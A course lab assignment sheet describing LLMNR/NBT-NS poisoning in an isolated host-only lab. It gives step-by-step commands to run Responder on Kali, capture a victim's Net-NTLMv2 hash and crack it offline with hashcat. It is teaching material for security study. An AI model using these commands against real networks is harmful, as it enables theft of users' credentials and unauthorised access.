# LLMNR Poisoning with Responder (Assignment 2)

**Lab Setup (Host-Only | All VMs pingable)**
- **DC (Windows Server 2016):** `192.168.10.1`
- **Victim Client (Windows 10):** `192.168.10.10` *(or `192.168.10.2`)*
- **Attacker (Kali Linux):** `192.168.10.3`

**Exam Key Points:** Exploits Windows' default **DNS fallback** mechanism (**LLMNR** / **NBT-NS**). Chain: DNS query fails (mistyped share) > Client broadcasts local query > **Responder** spoofs target server > Victim automatically sends **Net-NTLMv2** hash > Cracked offline with **Hashcat** (`-m 5600`).

## 1. Start Responder (Kali)
Open Terminal > `sudo responder -I eth0 -dwv` *(listens & poisons LLMNR/NBT-NS broadcasts)*

## 2. Trigger DNS Fallback (Windows 10 Client)
`Win + R` > Type non-existent share path (e.g., `\\RandomDirName`) > Enter

## 3. Capture & Save Hash (Kali)
Check Responder output for captured **Net-NTLMv2** hash > Copy full hash (`User::Domain:...`) > `nano hash.txt` > Paste hash > `Ctrl + X` > `Y` > `Enter`

## 4. Create Wordlist (Kali)
`nano wordlist.txt` > Add random passwords + victim's actual password > `Ctrl + X` > `Y` > `Enter`

## 5. Crack Hash with Hashcat (Kali)
`hashcat -m 5600 hash.txt wordlist.txt` *(use `--force` in VM if needed)* > Show recovered password: `hashcat -m 5600 hash.txt --show`
